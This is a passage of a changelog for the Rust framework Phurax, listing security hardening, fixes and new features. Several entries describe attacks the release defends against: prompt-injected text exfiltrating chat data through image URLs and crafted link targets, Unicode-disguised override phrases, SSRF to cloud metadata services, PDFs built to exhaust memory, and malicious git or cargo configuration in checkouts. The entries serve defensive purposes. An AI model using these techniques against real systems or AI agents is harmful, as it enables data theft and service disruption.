  is no longer continued, and a trusted proxy's request is continued only if it names its hops
  (`X-Forwarded-For` or `Forwarded: for=`) and all of them are trusted proxies; message consumers
  link to the producer's trace instead of continuing it.
- LLM: built-in personal-data patterns match ASCII digits only, and the IBAN check no longer panics
  on digits of other scripts (fullwidth, Devanagari), which aborted requests and streams.
- LLM: tool-call arguments, tool results and approval events that `Agent::chat_streamed` and AG-UI
  send to frontends pass `[llm] answer_guard` like the answer. Personal data is no longer put back
  into placeholders inside URLs or Markdown link and image targets. Images that load from another
  host are withheld (`[WITHHELD_IMAGE]`), so steered text cannot send conversation data out through
  an image URL. Image targets are judged as a renderer reads them (character references with any
  number of leading zeros, Markdown escapes), at any length, and a numeric reference CommonMark
  reads differently is withheld; `src=` hidden in other attributes, `<image>`, `poster`, `srcset`,
  `background`, `href` on non-links, CSS `url()` in `style` and in any other attribute (SVG
  `filter`, `fill`, `mask`, `clip-path`, `stroke`, `marker-*`, `cursor`), event handlers and
  elements such as `<script>`, `<style>`, `<iframe>`, `<object>`, `<link>` and `<meta>` are withheld
  too. A reference image at the very end of an answer (`![ref]`), inline images CommonMark would
  read as references and, in answers with an image, reference definitions to other hosts are
  withheld; a `!` before a withheld image no longer leaves `![WITHHELD_IMAGE]`, what the guard takes
  out can no longer close a tag around a loading attribute (the result is checked again), and tags
  continued in a block quote are withheld. In streams, unfinished images, tags and links are held
  back and defused past 4 KiB instead of going out in pieces, pieces never end in `!` or a
  backslash or leave a construct open for the next piece, held text is read again only after it has
  grown by an eighth (linear work), text held past 64 KiB goes out defused, and a private key
  without its end is withheld up to its end. API keys kept in the secret store, also rotated ones,
  are withheld from answers and outbound tool arguments.
- LLM: personal data is not put back into a placeholder anywhere in a URL or a Markdown link or
  image destination (also `<…>` with spaces), a reference definition, an autolink or an HTML tag
  (also a tag the placeholder itself would begin, `<[EMAIL_1] style=…>`, and links or tags a code
  span, comment or CDATA section seemed to hide), also across stream pieces; `<[EMAIL_1]>` alone is
  put back. Only ASCII spaces, tabs and line breaks end a URL, so a no-break space, U+3000, U+2028
  or an invisible character no longer does; bare hosts with a path (`example.com/?q=`) and URLs
  written with escapes or character references count as URLs, and a vertical tab no longer hides a
  link destination or reference definition. A placeholder whose surrounding text would make the
  value part of another e-mail address or host (`[EMAIL_1].evil.example`, `[EMAIL_1]@x`,
  `[IBAN_1]@evil.example`, `x.[EMAIL_1]`, also written with escapes or character references) stays a
  placeholder; streams hold it back until the next characters decide (at most 256 bytes) or the
  answer ends. Restoring stays linear in text without spaces.
- LLM: Redis keys of paused agent runs and token budgets carry `app.namespace`, stored runs are
  bound to it, and budget keys are encoded unambiguously, so applications sharing a Redis no longer
  see each other's runs or budgets.
- LLM: an approver must belong to the caller's tenant, or to none when the caller has none; a paused
  call of a caller whose credential has no `exp`, or that the server can revoke (API keys, browser
  and passkey sessions), can be approved for `requester_ttl_secs` only.
- LLM: A2A and AG-UI limit agent runs per caller (`max_runs_per_minute`, 30; A2A counts only
  `message/send`, so polling with `tasks/get` uses up no runs); AG-UI no longer takes
  assistant messages of the client as the agent's own turns. Eval Markdown summaries no longer form
  www/e-mail autolinks or @mentions.
- MCP: `[mcp] resource` is required in prod with OIDC (OAuth metadata no longer follows the `Host`
  header), and outside prod only a plain host name is used; anonymous callers are rate-limited per
  address instead of sharing one bucket; resource template variables refuse percent-encoded,
  backslash and control-character traversal; tools that an agent calls only after approval are not
  served unless `serve_approval_tools = true`. The rate-limit map stays bounded without forgetting
  a caller close to its limit: callers with fewer than half their calls go first, then anonymous
  callers of one `/24` (IPv6 `/48`), never a wider network, share a window with the most calls of
  any of them; past 100,000 anonymous windows new anonymous callers of a `/16` (IPv6 `/32`) holding
  more than the average are refused, past 200,000 every new anonymous caller. Elicitation:
  anonymous callers share half of the open-request pool, and when a share is full the oldest
  request of the caller with the most open requests ends instead of new callers being refused.
- MCP and agents: the prompt-injection scanner normalises Unicode (NFKD, combining marks, Cyrillic,
  Greek, Armenian, Cherokee, Coptic, Lisu, Latin small capital and IPA look-alikes, and every other
  character Unicode's confusables data (UTS #39, 18.0.0) gives a single Latin letter as prototype,
  from a generated table without a new dependency; `I`, `l` and vertical bars read as one letter;
  invisible characters standing in for spaces), matches override phrases across line breaks and
  blank lines, and scans remote tool schemas as text.
- Knowledge: a prompt-injection phrase split between two passages, between a document's title and
  its text, or across line breaks is found when the document is added (each passage is scanned as
  the model sees it, with its title, and the whole text once more).
- REST client: relative paths with control characters or leading or trailing spaces are refused, and
  a check after parsing refuses any path whose segments the URL parser would remove. SSRF:
  `64:ff9b:1::/48` and `::ffff:0:a.b.c.d` are blocked.
- Knowledge: everything the PDF library does while it loads a file (decoding cross-reference and
  object streams with every filter in a chain, including LZW, ASCII85 and PNG predictor rows;
  copying stream data; following `/Length` references; parsing object-stream entries) is measured
  before the load and counted against `max_pdf_decompressed_bytes` and `max_pdf_work_bytes`. Small
  hostile files can no longer exhaust memory or overflow the stack (escaped names such as
  `/Encr#79pt`, `stream` followed by spaces, chained or LZW filters, huge `/Columns` predictors,
  never-ending cross-reference streams, overlapping streams, object streams naming each other).
  Encrypted PDFs with compressed objects are refused whatever their `/Type`; a page whose
  `/Contents` names one stream many times is charged before its content is built. What parsing
  builds in memory (about 120 bytes per two-byte number, 600 per array or content operator) is
  charged too: object parsing, every object-stream entry (repeated ones included), every
  cross-reference entry and every page or Form XObject content stream, before anything parses them.
  Cross-reference entries that point at no object are charged at every entry, a file with more than
  4096 of them is refused, and the PDF library's own log lines (one per broken entry) are counted
  instead of written to the application log.
- Knowledge: a PDF whose font CMap (`/ToUnicode`, a Type0 `/Encoding`) or Type1 font program nests a
  few thousand `[`, `(`, `<<` or `{` overflowed the stack of the PDF parser's thread and aborted the
  whole process. Every such stream in the document is now scanned before the parser runs, and one
  nested more than 64 deep is refused with `400`. The parser also runs on a thread of its own with a
  16 MiB stack instead of a 2 MiB blocking thread.
- Knowledge: font CMaps are charged against `max_pdf_work_bytes` before the parser runs: 256 bytes
  per code of a `/ToUnicode` range held while the page is read (one `<00000000> <FFFFFFFF>` range
  built gigabytes from a file of under 1 KB), text bytes × code ranges of a Type0 encoding (45 s of
  CPU from a 12 KB file), and the parse of every CMap and Type1 program on every page that loads
  the font, per byte and per value as measured on the parsers (a 29 KB file had kept a parser
  thread busy for 52 s); a stream that is both a font's `/ToUnicode` and its `/Encoding` is charged
  for both parses. Groups the CMap parser skips (a range running backwards) no longer stop the
  count, and wherever the check expects the parser to fail it counts everything the parser could
  still insert.
- Knowledge: the PDF check walks what a font or colour space refers to once per object instead of
  once per name, charges the walk at what it costs (about 1 KiB per reference) and stops once
  `max_pdf_work_bytes` is used up (a 5 MB file had held a parser thread for 17 s before it was
  accepted).
- `cargo-phurax pki` no longer lets git discover a repository inside the key directory: a checkout
  that commits `pki/` laid out as a git directory (with `core.fsmonitor`) could run commands. Git
  now gets the enclosing work tree's `.git` explicitly, with fsmonitor and hooks off.
- The CLI no longer writes through symbolic links: `skill`, `new`, `add`, `kube`, `sbom`, `cbom`,
  `aibom`, `third-parties`, `threat-model`, `data-map`, `api-diff --save`, `proto` and `pki` refuse
  a link in a relative output path and replace files atomically.
- `cargo-phurax audit` runs the installed `cargo-deny`/`cargo-audit` directly, so an `[alias]` in
  the checkout's `.cargo/config.toml` cannot redirect it. cargo-phurax can be called directly as
  `cargo-phurax <command>`, warns when an `[alias] phurax` shadows `cargo phurax` in the checkout,
  and refuses to run when cargo started it while such an alias is visible; use `cargo-phurax …` in
  repositories you did not write.
- `cargo-phurax sbom` and `cargo-phurax audit` start cargo outside the project
  (`--manifest-path`), and cargo-deny gets the metadata cargo-phurax made there: cargo reads its
  configuration and rustup the toolchain from the directory they start in, so a checkout's
  `[build] rustc`, credential provider or `rust-toolchain.toml` no longer runs (before, only the
  rustc wrappers were switched off, and cargo-deny ran `cargo metadata` in the project itself).
  `--checkout-config` restores the old behaviour for trusted projects. New `--project DIR` works
  on a checkout from a directory outside it.
- `cargo-phurax new --phurax-git` refuses any credentials in the URL (also a token as the user
  name).
- `cargo-phurax pki` refuses to write keys into a Docker build context that does not exclude them,
  also reading BuildKit's `<Dockerfile>.dockerignore` files and Dockerfile variants
  (`Dockerfile.prod`, `app.Dockerfile`), every context on the key's path (not only the nearest)
  and Dockerfiles in other directories built with a parent as context. `cargo-phurax kube` escapes
  values as YAML (a version with a line break can no longer add documents), and its NetworkPolicy
  also restricts egress: no access to the cloud metadata service (169.254.169.254; IPv6
  fd00:ec2::254 on AWS, fd20:ce::254 on GCP, fd00:c1::a9fe:a9fe on OCI), the GKE metadata server
  (169.254.169.252), Alibaba Cloud (100.100.100.200), ECS task credentials (169.254.170.2) or the
  EKS Pod Identity Agent (169.254.170.23, fd00:ec2::23). With `--host` the Ingress no longer
  publishes `/q/*` (health, metrics, OpenAPI, Dev UI), and its comment says to list only the
  ingress controller in `trusted_proxies`, never the whole pod network.
- Dev Services: PostgreSQL, MySQL, SQL Server, Oracle and the Keycloak administrator use a random
  password per container (128 bits) instead of a fixed one. It is kept when the container is reused
  and is never on a command line.
- `cargo-phurax data-map`: endpoints also list classified types nested in their request or response
  (in fields of classified types, and through the JSON schema with `openapi`), so `--check` catches
  a nested `secret` field.
- `cargo-phurax api-diff`: accept keys carry a 128-bit digest (32 hex digits) instead of 32 bits,
  so a later change can no longer be ground onto an accepted key; keys with the old digest are not
  honoured, and the report prints the new key to accept after review.
- Release: binaries are built in a job without `id-token`; a separate job checks their SHA-256 sums,
  attests and publishes them. CI: the Oracle Instant Client is pinned to a version and checked
  against its SHA-256.

### Fixed

- Audit events are no longer lost when a library on the same thread has just asked whether a
  disabled log target is enabled (`log::log_enabled!`, e.g. in HTTP and database clients). The
  next `phurax::audit` event could be missing from the log, the audit trail and the security
  event stream.
- WebTransport builds again with h3-webtransport 0.1.3 (stream classification moved to
  `BiStreamResolver`); the first frame of a new stream is now read in its own task, bounded by
  the idle timeout, so a silent stream holds up no other stream.
- The SQL Server-only test build no longer fails on an unused `mut` (fault tests).
- Fault tolerance: constraint and data errors of SQL Server (547, 515, 2628/8152, 245, 8114,
  241/242, overflows, division by zero), Oracle (ORA-02291/02292, ORA-01400/01407, ORA-02290,
  ORA-12899, ORA-01438, ORA-01722, date conversion errors, ORA-01476), MongoDB (121 document
  validation, 10334 document too large) and Cassandra (`Invalid`, values that do not serialize or a
  key too long) no longer count as faults for `#[retry]` and `#[circuit_breaker]`, as SQLSTATE
  `22`/`23` already did: a caller with bad input can no longer open a breaker shared by every
  caller. They stay `500`s. New `phurax_mssql::is_input_error` and `phurax_oracle::is_input_error`.
- Oracle: a panic in code run on a transaction's session (`tx.with(…)`, outbox and processed
  stores) now drops the session from the pool at once, also with `db.reset_sessions = false` (it
  went back to the pool with the state the code had set). The work is rolled back; `commit` then
  fails, `rollback` succeeds.
- Messaging: JetStream consumers (`messaging.nats.jetstream = true`) whose group and topic map to
  the same durable name (`orders.placed` and `orders_placed`, groups `x.y` and `x_y`) shared one
  durable, so one handler received the other topic's messages and the other's were never consumed.
  Such a pair is now a start error naming both; a durable found on the server is used only if it
  filters exactly the topic and, when it carries phurax's description (set on new durables: group
  and topic), names this group and topic. Existing durables keep their names and positions.
- Audited server-streaming and bidirectional gRPC methods are audited with the status the stream
  ends with (`499` if the caller goes away), not with `200` when it starts; the event carries
  `client_ip`.
- Two `cargo-phurax` messages (`skill`, `verify` lint hint) printed stray line breaks and spaces.
- AG-UI: a client that disconnects no longer aborts the run before its tokens are counted; the
  run stops at the next piece and pays for what it used.
- Tests that start several applications with the `oidc` extension at once failed with
  `File exists (os error 17)`: each start deleted and re-created the realm file of the Keycloak
  Dev Service. The file is now replaced in one step.
- The files of a new project (`cargo-phurax new`) were not formatted as `cargo fmt` formats them.
- Callers that stop waiting (a request that times out, a client that disconnects) no longer leave
  state behind:
  - A job started with `Scheduler::trigger` was marked as running for ever and never ran again.
    The run and its bookkeeping now finish without the caller.
  - A `#[circuit_breaker]` whose trial call was abandoned stayed half-open and failed every call
    until a restart. It now opens again and allows the next trial after `open_for`.
  - `#[cached(store = "redis")]` pinned a key to the next loaded value for the life of the
    process, past its TTL and invalidation, when a load was abandoned.
- The macro diagnostics test (`cargo test -p phurax --test ui`) expected output from before
  `Secrets` became injectable.
- Extensions stop in reverse start order: the scheduler and messaging stop before the database,
  and observability flushes spans and metrics last instead of first.
- OpenTelemetry: `[otel]` is checked completely before any exporter is created.
  - A second start in the same process (several applications in one test binary) no longer
    creates exporters that it never attaches. Such exporters replaced the running ones, and
    `flush` could then wait forever on a finished runtime.

### Added
- For coding agents:
  - The Phurax skill: a guide, a reference, errors with their fixes, and recipes for REST, tests,
    Postgres with tenants, events and jobs, and gRPC. The recipes are compiled with the framework
    and the REST recipe runs with its tests. `cargo-phurax skill [--global | --dir DIR]` installs
    it; `cargo-phurax new` puts it into every project, with a `CLAUDE.md` that points to
    `AGENTS.md`.
  - `cargo-phurax verify`: format check, clippy with `-D warnings`, tests, and a list of every
    endpoint, RPC and tool that is callable without a login.
- gRPC services (feature `grpc`, `cargo-phurax add grpc`):
  - `#[grpc("package.Service")]` on an impl block makes its `#[rpc]` methods gRPC methods,
    served over HTTP/2 on the application's port. `#[grpc_message]` makes a struct a protobuf
    message (`#[tag(N)]` on every field); no build script, no `protoc`.
  - An RPC without an access rule does not build. The rule runs before the request message is
    read; `#[derive(Validate)]`, `#[audited]`, `#[rate_limit]`, the global limits and
    `http.max_body_bytes` apply as for REST endpoints, and `grpc-timeout` is honoured.
  - `Error` maps to gRPC status codes; internal errors answer `INTERNAL` with an error id only.
    Non-gRPC content types (`415`), HTTP/1.1 (`505`) and compressed messages are refused.
  - `cargo-phurax proto` writes the `.proto` files of the services; `cargo-phurax routes` and the
    Security Dev UI list gRPC methods.
  - Spans (`grpc.request`) and the metrics `rpc_server_requests_total` and
    `rpc_server_duration_seconds`.
  - Streaming in both directions: `Streaming<Message>` as the request, `ResponseStream<Message>`
    as the response. The access rule runs before the first message is read; every message of a
    request stream is limited to `http.max_body_bytes` and validated. Response streams apply
    backpressure, stop when the caller goes away and end at the caller's `grpc-timeout`.
  - Tests: `app.grpc("package.Service/Method").header(…).call(&request)`, and
    `.stream(&[requests])` for streaming methods.
- Secrets from mounted files and HashiCorp Vault (`[secrets]`, feature `vault`):
  - `[secrets] dir` (every file is one key, `db__password` → `db.password`), `[secrets.files]`
    and `[secrets.vault]` (KV v2, `auth = "token"` or `"kubernetes"`) are merged into the
    configuration at startup and read again every `refresh_secs` (default 30).
  - `phurax::Secrets` (`get`, `subscribe`) gives the current values; the Postgres pool uses a
    rotated `db.password` or `db.url` for new connections without a restart.
  - Values are never logged or shown: `Secret` prints `***`, changes are audited by key name, the
    Dev UI masks every key from a secret source. A failing source keeps the last good values.
  - Vault: `https` outside dev/test, no redirects, bounded responses, error texts not passed on.
  - `cargo-phurax kube --secret-files SECRET` mounts a Secret as such a directory.
- OpenTelemetry log export (`[otel] logs`, `logs_level`):
  - Log events and audit events go to the OTLP collector as log records (`/v1/logs`), with the
    trace and span id of their request.
  - The exporter's own HTTP stack and the SDK are excluded, and exports run with telemetry
    suppressed, so there is no feedback loop.
- Rate limits per principal and per tenant:
  - Configured with `[http.rate_limit] per_principal` and `per_tenant`, and checked after
    authentication.
  - Over the limit, the answer is `429` with `Retry-After`; the refusal goes to the audit log and
    `http_server_rate_limited_total`.
  - `store = "redis"` shares the counters between instances, with hashed keys. While Redis is
    down, each instance counts on its own.
  - New `Extension::provides_identity`: authenticating extensions are wrapped outermost.
- Rate limits per endpoint: `#[rate_limit(per_second | per_minute | per_hour = N)]` on an
  endpoint or a whole controller.
  - Counted per principal, and per client address for anonymous requests. Refused requests count
    too.
  - Uses the same store as the global limits (memory or Redis); the answer is `429` with
    `Retry-After`.
  - Shown by `cargo-phurax routes` and in OpenAPI (`429`, `x-phurax-rate-limit`).
  - The client address is available to handlers and layers as the request extension
    `phurax::web::hardening::ClientIp`.
  - `RateStore::hit_period` serves windows other than a minute.
- REST client authentication: `[rest_clients.<name>.oauth2]`.
  - Client credentials, with tokens cached until shortly before they expire.
  - A single token request for concurrent calls, and one retry with a new token after `401`.
  - Tokens go only to the client's own origin.
  - The secret is never shown in logs, errors or `Debug`.
- REST client mTLS: `[rest_clients.<name>.tls]`, with a client certificate (also for the token
  endpoint) and an extra trusted CA. The `http_client_request_duration_seconds` label
  `error_type` gains `auth` for token failures.
- API keys for machine clients (`[auth.api_keys]`, header `X-API-Key: phx_<id>_<secret>`):
  - **Principal:** each key carries roles, permissions and a tenant, and the request runs under
    the endpoints' access rules.
  - **Storage:** only SHA-256 hashes are stored, and hashes are compared in constant time.
  - **Errors:** refusals all look the same, and the audit log records the key id only.
  - **Keys from the configuration:** created with the new `cargo-phurax api-key <name>`.
  - **Keys at runtime with `postgres`:** `ApiKeys::issue`, `revoke` and `list` (table
    `phurax_api_keys`), with expiry, rotation through several keys per client and `last_used_at`.
- Cookie sessions for browser frontends (`[auth.session]`, backend-for-frontend):
  - **Login:** OIDC authorization code flow with PKCE, bound to the browser by a `state` cookie,
    single use, `return_to` local paths only.
  - **Endpoints:** `/auth/login`, `/auth/callback`, `/auth/session` and `/auth/logout`, which
    returns the identity provider's logout URL.
  - **Cookie:** `__Host-phurax-session` (`HttpOnly`, `Secure`, `SameSite=Lax`), with a new id
    for every login.
  - **Session data:** encrypted with AES-256-GCM under a key derived from the cookie value, in
    memory or Redis.
  - **Tokens:** access tokens are renewed with the refresh token.
  - **CSRF:** changing requests need `X-CSRF-Token`, and cross-site requests are refused.
  - **Extension order:** identity extensions added with `PhuraxBuilder::extension` keep their
    order among each other.
- WebSockets: browser authentication with short-lived, single-use tickets (`WsTickets::issue`),
  offered as a `phurax.ticket.<ticket>` subprotocol instead of a token in the URL; in memory or,
  for several instances, in Redis (`[http.websockets] ticket_store = "redis"`).
- WebSocket tickets: at most `max_tickets_per_subject` (20) unused tickets per principal, shared
  through Redis with a hashed subject. Beyond that, `WsTickets::issue` answers `429`. New:
  `Error::too_many_requests` (429) and `TicketStore::hold`/`release`.
- `cargo-phurax kube`: hardened Kubernetes manifests (Deployment with probes and a restricted
  pod security context, Service, ServiceAccount without token, NetworkPolicy, PodDisruptionBudget).
- `cargo-phurax kube`: `--host` adds an Ingress with TLS only (`--tls-secret`, `--ingress-class`,
  `--cert-manager-issuer`; `--ingress-namespace` limits the NetworkPolicy to the ingress
  controller), `--max-replicas`/`--cpu-target` a HorizontalPodAutoscaler (the Deployment then
  leaves the replica count to it), `--secret-env NAME=secret/key` single variables from Secret
  keys (references only).
- Messaging transport security: Kafka with TLS/SASL (librdkafka built with OpenSSL), NATS with
  TLS/mTLS, token or user/password. Prod refuses unencrypted broker connections unless
  `messaging.allow_plaintext = true`; disabling certificate/hostname verification and SASL/PLAIN
  without TLS are startup errors.
- NATS JetStream (`messaging.nats.jetstream = true`): acknowledged publishes, durable pull
  consumers with explicit ack, stream created in dev/test.
- Dev Services recreate a container when its command, environment or ports change.
- Dev UI pages **Outbox** (messages not sent yet and given-up ones with attempts, next attempt and
  last error; payload sizes only, `Outbox::entries`) and **OpenTelemetry** (effective export
  settings, collector password masked, `OTEL_EXPORTER_OTLP_HEADERS` only as set/unset, the
  page's own `traceparent`), with JSON twins.
- Dev UI pages **Messaging** (broker, consumers with groups and dead-letter topics) and **MCP Tools**
  (access rules, read-only/destructive), with JSON twins; `cargo-phurax routes` lists MCP tools and
  consumers too. `PHURAX_PRINT_ROUTES` now prints `{"routes": [...], "tools": [...], "consumers": [...]}`
  (the CLI still reads the old array).
- Container images of the examples (`examples/Dockerfile`: distroless, non-root, digest-pinned
  bases, `--locked`), published to GHCR on release for amd64/arm64, signed with cosign (keyless)
  and attested (SBOM, SLSA provenance); CI builds and smoke-tests them on every pull request.
- Releases: `cargo-phurax` binaries for Linux (x86_64, aarch64) and macOS (aarch64) with SBOM,
  checksums and signed SLSA build provenance (`gh attestation verify`).
- Permissions: `#[permissions_allowed("documents:delete")]`, role → permission mapping in
  `[auth.permissions]` with `resource:*` and `*` wildcards, and `auth.oidc.permissions_claim` to
  read permissions from the token. Wildcards in required permissions are a compile error.
- Policies: attribute-based rules as `Policy<R>` types, checked with `principal.authorize(&r, &P)`;
  denials return `403` and are logged with the policy name. OpenAPI, the Security Dev UI and
  `cargo-phurax routes` show permission rules.
- Dev UI at `/q/dev` (dev profile, localhost only): overview, effective configuration with secrets
  and URL passwords masked, components, running Dev Services and live health checks; every page
  has a JSON twin for agents (`/q/dev/index.json`, …).
- Multi-tenancy: `#[tenant]` column in `#[derive(Entity)]`, `Tenant` extractor from the verified
  token, `Repository::tenant(&tenant)` with tenant-filtered queries; unscoped access to
  tenant-scoped entities is a compile error. `TestIdentity` accepts `user@tenant; roles`.
- Messaging (features `nats`, `kafka`): `#[consumer]` / `#[incoming("topic")]` with typed JSON
  payloads, `Messaging::publish`, dead-letter topics for oversized, undecodable and failed messages,
  compile-time topic validation, health checks and NATS/Kafka Dev Services. Kafka uses consumer
  groups with commits after handling and an idempotent producer.
- `Extension::on_start` hook, `DevService::host_port`, `TestApp::container`.
- Validation: `#[derive(Validate)]` with `length`, `range`, `email`, `url`, `pattern`, `not_blank`,
  `required`, `nested`, `custom`; `Json<T>`/`Query<T>` endpoint parameters are validated
  automatically, failures are `422` problem responses with field paths and messages that never echo
  values; the rules appear in the OpenAPI schema. JSON body errors are problem responses without
  the submitted values (`400` malformed, `415` wrong content type, `422` wrong content).
- Core: typed configuration (`phurax.toml`, profiles, `PHURAX_*` overrides), dependency injection
  with startup cycle detection, problem-details errors, extension API.
- AI security (feature `ai`): MCP server (Streamable HTTP) for `#[tools]` / `#[tool]` methods
  with compile-time deny-by-default access rules, per-caller tool visibility, audit records,
  rate limits, origin checks and OAuth protected resource metadata; prompt-injection guards
  (`scan`, `sanitize`, `wrap_untrusted`) applied to tool output. MCP tools are listed in the
  Security Dev UI.
- MCP resources (`#[resource("scheme://path/{var}")]`, static and templated, compile-time checked
  against the parameters) and prompts (`#[prompt]`), each with a mandatory access rule, per-caller
  visibility, audit and rate limit; resource content passes the output guard, prompt arguments are
  sanitized. Shown in the Dev UI (MCP Tools page), `cargo-phurax routes` and the security overview.
- MCP streaming: tools take `progress: Progress`; calls with a `progressToken` that accept
  `text/event-stream` are answered as SSE with `notifications/progress`, then the result.
- MCP tool and prompt arguments with `#[derive(Validate)]` are validated before the call; field
  errors are returned as `structuredContent.errors` without echoing values.
- MCP refuses to start with two tools/prompts of the same name or two resources with the same URI.
- Macros: `#[application]`, `#[service]`, `#[config]`, `#[controller]` with `#[get]`/`#[post]`/
  `#[put]`/`#[patch]`/`#[delete]`, `#[permit_all]`/`#[authenticated]`/`#[roles_allowed]`
  (deny-by-default, enforced at compile time), `#[audited]`, `#[derive(Entity)]`, `#[phurax::test]`.
- Extensions: observability (logs, health, Prometheus metrics), PostgreSQL (`Repository<T>`,
  migrations), Redis, OIDC/JWT, OpenAPI 3.1 + Swagger UI, Dev Services (Postgres, Redis, Keycloak).
- Fault tolerance: `#[retry]` (exponential backoff with jitter, server errors only),
  `#[timeout]` (per attempt, `503`) and `#[circuit_breaker]` (fails fast with `503`, half-open
  trial) on any `async fn … -> Result<T>`, in a fixed order; `Error::unavailable` (503).
- `#[cached(ttl, max, name)]`: in-memory caching of `Ok` results keyed by all parameters
  (tenant-safe, `Principal` refused at compile time), single computation per key, expiry and
  size bound, `phurax::cache::invalidate`/`invalidate_all`/`stats`, Dev UI page `/q/dev/caches`.
- HTTP hardening for every application: security headers (CSP, HSTS in prod, nosniff, frame and
  referrer policies, COOP/CORP), `no-store` for authenticated responses, CORS only for listed
  origins (`"*"` with credentials refused), body size limit (413) and request timeout (503) as
  problem responses, optional per-client rate limit with trusted proxies (`[http]`). Swagger UI
  under its own CSP without inline scripts.
- OpenTelemetry semantic-convention names for the HTTP metrics: `http.server.request.duration` and
  `http.client.request.duration` (new: REST client calls, `http_client_request_duration_seconds`
  in Prometheus) with `http.request.method`, `http.route`, `http.response.status_code`,
  `server.address`, `error.type` and the conventions' buckets; `/q/metrics` is unchanged;
  `[otel] metric_names = "prometheus"` keeps the old names.
- Messaging metrics: `messaging_client_operation_duration_seconds`,
  `messaging_client_sent_messages_total`, `messaging_process_duration_seconds`,
  `messaging_client_consumed_messages_total` (OpenTelemetry: `messaging.client.operation.duration`,
  `messaging.client.sent.messages`, `messaging.process.duration`,
  `messaging.client.consumed.messages`) and `messaging_dead_letters_total`.
  - Labels cover system, topic (at most 200 topics, then `other`), handler and error type.
- Outbox backlog:
  - The gauges `outbox_pending_messages`, `outbox_failed_messages` and
    `outbox_oldest_pending_age_seconds`, plus `Outbox::backlog()`.
  - An optional readiness check (`[outbox] ready_max_pending`, `ready_max_age_secs`).
- OpenTelemetry metrics (feature `otel`): every `metrics` metric (framework and application) is
  exported via OTLP next to Prometheus (`[otel] metrics`, `metrics_interval_secs`), flushed on
  shutdown; `phurax::metrics` re-export for application metrics; Prometheus histogram upkeep.
- OpenTelemetry tracing (feature `otel`): OTLP/HTTP export with batching, parent-based sampling,
  `service.name`; request spans named after the route, continuing W3C `traceparent`; helpers
  `current_trace_headers` / `continue_trace` to propagate context; flush on shutdown. Request
  spans (with or without `otel`) no longer record the URI, so query strings never reach logs.
- Messaging with `otel`: producer and consumer spans, W3C trace context in Kafka and NATS
  (core and JetStream) headers, kept for dead letters; other message headers are ignored.
- Security Dev UI at `/q/dev/security`, audit events on `phurax::audit`.
- WebSockets (feature `websockets`): `WsUpgrade` endpoint parameter with the endpoint's access
  rule on the handshake, cross-site WebSocket hijacking protection (same origin or
  `[http.websockets] allowed_origins`), `max_message_bytes` and `max_connections` (503);
  `phurax::sse` for server-sent events.
- Scheduler (built in): `#[scheduled]` impl blocks with `#[every("30s")]` and `#[cron("0 3 * * *")]`
  methods (UTC, 5 or 6 fields), no overlapping runs, failures and panics logged and counted,
  per-job switches and schedule overrides under `[scheduler.jobs.<name>]`, injectable `Scheduler`
  with job status and `trigger`, Dev UI page `/q/dev/jobs`, jobs in `cargo-phurax routes`.
- Cluster-wide jobs: `cluster` runs a job on one instance per tick, with a Postgres lock table
  (`phurax_job_locks`, database clock, crash-safe expiry `lock_at_most`); `ClusterLock` trait for
  other stores; Dev UI shows how many ticks ran elsewhere.
- CLI `cargo-phurax`: `new`, `add`, `list`, `dev`, `routes`, `sbom`, `audit`.
- Examples `hello` and `users`.
- Transactional outbox (`postgres` + `nats`/`kafka`): `Outbox::publish(&mut tx, topic, &value)`
  records messages in the caller's transaction (`phurax_outbox`); a relay on every instance sends
  them in order (`FOR UPDATE SKIP LOCKED`, at least once, exponential backoff, gives up after
  `max_attempts` without blocking later messages) and continues the recorded trace;
  `Messaging::publish_recorded`, `phurax::messaging::current_trace_context`.
- Idempotent consumers: `#[incoming("topic", idempotent)]` handles a message at most once per
  consumer (`phurax_processed_messages`, recorded only when the handler succeeds, kept for
  `idempotency.retention_hours`); `Processed::first_time` records it in the handler's own
  transaction for exactly-once effects. Every message carries a `phurax-message-id` header
  (`Messaging::publish_with_id`, `Outbox::publish_with_id`; the outbox keeps the id across
  resends); consumer methods may take a `MessageId`. Without a header, Kafka and JetStream
  positions serve as the id.
- REST client (feature `rest-client`): named clients from `[rest_clients.<name>]` injected via
  `#[rest_client("name")]`, default `RestClient`; SSRF protection in the resolver (loopback,
  private, link-local/metadata, CGNAT, multicast, reserved, embedded IPv4), on IP literals and on
  every redirect; paths cannot leave the base URL; no environment proxies; response size limit
  and timeouts; upstream failures mapped to `503`/`500` without leaking upstream bodies.
- REST client tracing: a `rest.client` span per call (method, host, status; no path or query);
  with `otel` the W3C `traceparent` is sent along, per client switchable with
  `propagate_trace = false`.
- `#[cached(store = "redis")]`: a cache shared by all instances, with hashed keys, per-tenant
  entries, stale values replaced after type changes and no outage when Redis is down.
  `cache::invalidate` and `cache::invalidate_all` are now `async`.
